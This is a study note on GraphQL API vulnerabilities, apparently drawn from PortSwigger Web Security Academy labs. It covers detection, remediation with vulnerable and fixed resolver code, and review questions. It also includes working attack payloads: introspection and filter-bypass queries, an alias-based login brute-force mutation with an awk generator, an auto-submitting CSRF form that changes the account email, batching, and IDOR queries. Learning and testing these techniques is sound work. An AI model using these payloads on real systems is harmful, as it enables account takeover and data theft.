# GraphQL API vulnerabilities

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *GraphQL API vulnerabilities*

Placeholder: `TARGET` is the vulnerable site.

## Description

GraphQL is a query language for APIs. The client says exactly which data it wants, and everything goes through **a single endpoint**, usually with `POST`.

| Term | Meaning |
| --- | --- |
| Schema | Definition of types, fields and operations |
| Query | Reads data (like `GET`) |
| Mutation | Changes data (like `POST`, `PUT` or `DELETE`) |
| Subscription | Receives data in real time, usually by WebSocket |
| Variables | Values sent separately, in JSON |
| Alias | A name to repeat the same operation in one request |
| Introspection | A query that returns the schema (`__schema`) |

**Common faults**

| Fault | Consequence |
| --- | --- |
| Introspection or suggestions enabled | The attacker sees the whole API |
| Arguments without access control | IDOR: reading other users' objects |
| Private fields in the schema | Passwords or emails exposed |
| Limits per HTTP request, not per operation | Brute force with aliases |
| Accepts `GET` or forms | CSRF |

## How to detect it

1. **Find the endpoint.** Send the universal query `query{__typename}` to:

```text
/graphql    /api    /api/graphql    /graphql/api    /graphql/graphql
```

Also with `/v1` at the end. If the answer includes `__typename`, it is GraphQL. An error such as "query not present" also gives it away.

2. **Try other methods:** `POST` with JSON, `GET` with `?query=`, and `POST` with `x-www-form-urlencoded`.
3. **Get the schema** with introspection. In Repeater: right-click > GraphQL > "Set introspection query", and then "Save GraphQL queries to site map".
4. If introspection is blocked, use the suggestions ("Did you mean...?"). The **Clairvoyance** tool rebuilds the schema from them.
5. Review each operation: which arguments it takes, whether it checks permissions, which fields it returns.

| Observation | Meaning |
| --- | --- |
| Consecutive IDs with one missing | Hidden object: ask for it directly |
| Fields such as `password`, `token`, `isAdmin` | Excessive exposure |
| Mutations that the website does not use | Hidden functions |

## How to fix or prevent it

1. Disable introspection and suggestions if the API is not public. It makes the attack harder, but it is not a replacement for authorization.
2. Review the schema so that it does not include private fields.
3. Check permissions **in each resolver**, by object and by field.
4. Limit depth, number of aliases and root fields, query size and cost.
5. Against CSRF: accept only `POST` with `application/json`, validate the content type and use tokens.

Vulnerable:

```javascript
getUser: (_, { id }) => db.users.findById(id)
```

Fixed:

```javascript
getUser: (_, { id }, { user }) => {
  if (!user || (String(user.id) !== String(id) && !user.isAdmin)) throw new GraphQLError('Forbidden');
  return db.users.findById(id, { select: ['id', 'username'] });
}
```

## Techniques and payloads

### 1. Introspection

**Short test:**

```json
{"query":"{__schema{queryType{name}}}"}
```

**Useful summary** of operations and arguments:

```graphql
{__schema{queryType{fields{name args{name}}} mutationType{fields{name args{name}}} types{name fields{name}}}}
```

If Burp's full query fails, remove `onOperation`, `onFragment` and `onField`, which many servers do not accept.

### 2. Read hidden objects and fields

**When:** the list shows consecutive IDs and one is missing.

**Identify:** with introspection, look for fields that the website does not request.

```graphql
query { getArticle(id: 3) { title isPrivate accessCode } }
```

**When:** there is a query that takes an `id` and returns sensitive data:

```graphql
query { getUser(id: 1) { username password } }
```

Labs:

- Accessing private GraphQL posts (Apprentice)
- Accidental exposure of private GraphQL fields (Practitioner)

### 3. Hidden endpoint and introspection filter

**When:** the website does not use GraphQL visibly, or introspection is "not allowed".

**Identify:** `GET /api` returns "Query not present".

```text
/api?query=query{__typename}
```

GraphQL ignores spaces, line breaks and commas, but a filter that looks for `__schema{` does not:

```text
/api?query=query{__schema%0a{queryType{name}}}
```

If it is still blocked, try another method: the filter may apply only to `POST`.

Lab: Finding a hidden GraphQL endpoint (Practitioner)

### 4. Brute force with aliases

**When:** the limit counts HTTP requests.

```graphql
mutation {
  a0: login(input:{username:"USER", password:"123456"}) { success token }
  a1: login(input:{username:"USER", password:"password"}) { success token }
}
```

Generator:

```bash
awk 'BEGIN{print "mutation {"} {printf "a%d: login(input:{username:\"USER\", password:\"%s\"}) { success token }\n", NR, $0} END{print "}"}' passwords.txt
```

When pasting it, delete the variables and `operationName`. Look for `true` in the response.

Lab: Bypassing GraphQL brute force protections (Practitioner)

### 5. CSRF

**When:** the endpoint accepts forms and there is no token.

**Identify:** in Repeater, use "Change request method" twice, and send the body encoded.

```html
<form method="POST" action="https://TARGET/graphql/v1">
  <input type="hidden" name="query" value="mutation changeEmail($input: ChangeEmailInput!) { changeEmail(input: $input) { email } }">
  <input type="hidden" name="operationName" value="changeEmail">
  <input type="hidden" name="variables" value='{"input":{"email":"test@example.com"}}'>
</form>
<script>document.forms[0].submit();</script>
```

Lab: Performing CSRF exploits over GraphQL (Practitioner)

## Beyond the Academy

Additions that do not come from the Academy.

### Batches

Besides aliases, some servers accept an array of operations:

```json
[{"query":"{__typename}"},{"query":"{__typename}"}]
```

If it returns two answers, it is another way to avoid limits.

### Reach an object by another path

Permission may be checked in `user(id:)`, but not in the relations:

```graphql
{ post(id: 1) { author { email privateNotes { text } } } }
```

Look for every path in the schema that leads to a sensitive type. Also try `node(id: "...")`, which in Relay loads any object. IDs are usually Base64 (`User:1`).

### Classic injections in arguments

Arguments can reach SQL, NoSQL, commands or URLs (SSRF). Test them like any other parameter.

### Open consoles

```text
/graphiql   /playground   /altair   /voyager   /console   /graphql/console
```

### Schema in the JavaScript

Even without introspection, the website's code contains its queries:

```bash
grep -oE '(query|mutation|subscription) [A-Za-z]+[^`"]*' app.js | sort -u
```

### Denial of service

Deep or circular queries can saturate the server. In a real engagement, do not run them: report the missing limit with a small, measured example.

### Tools

InQL (Burp extension), GraphQL Voyager for viewing the schema, `graphw00f` to identify the engine, and `graphql-cop` for common configurations.

### Avoiding false positives

- Introspection enabled in a public API is usually informative.
- GraphQL often responds `200` even with errors. Read the `errors` field.
- A field being in the schema does not mean you can read it. Try it.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Does disabling introspection fix a GraphQL API?</summary>

No. Error suggestions, the client's JavaScript and guessing can rebuild much of the schema. Authorization must hold when the attacker knows every field. Disabling introspection only slows the reconnaissance.

</details>

<details>
<summary>How do aliases defeat a limit on login attempts?</summary>

One HTTP request can contain the same mutation many times, each with a different alias. A limit that counts requests sees one. The control has to count operations, or apply inside the function that checks the password.

</details>

<details>
<summary>Why is authorization on <code>user(id:)</code> not enough?</summary>

The same type can be reached by other paths, such as `post { author { email } }` or `node(id:)`. A check in one resolver does not apply to the others. The rule belongs to the object or field, or to the business layer that all resolvers use.

</details>

<details>
<summary>Does the type system prevent injection?</summary>

Only in part. An `Int` argument cannot carry SQL, but a `String` or a custom scalar reaches the resolver as the client sent it. If the resolver concatenates it into a query, command or URL, the usual injection applies.

</details>
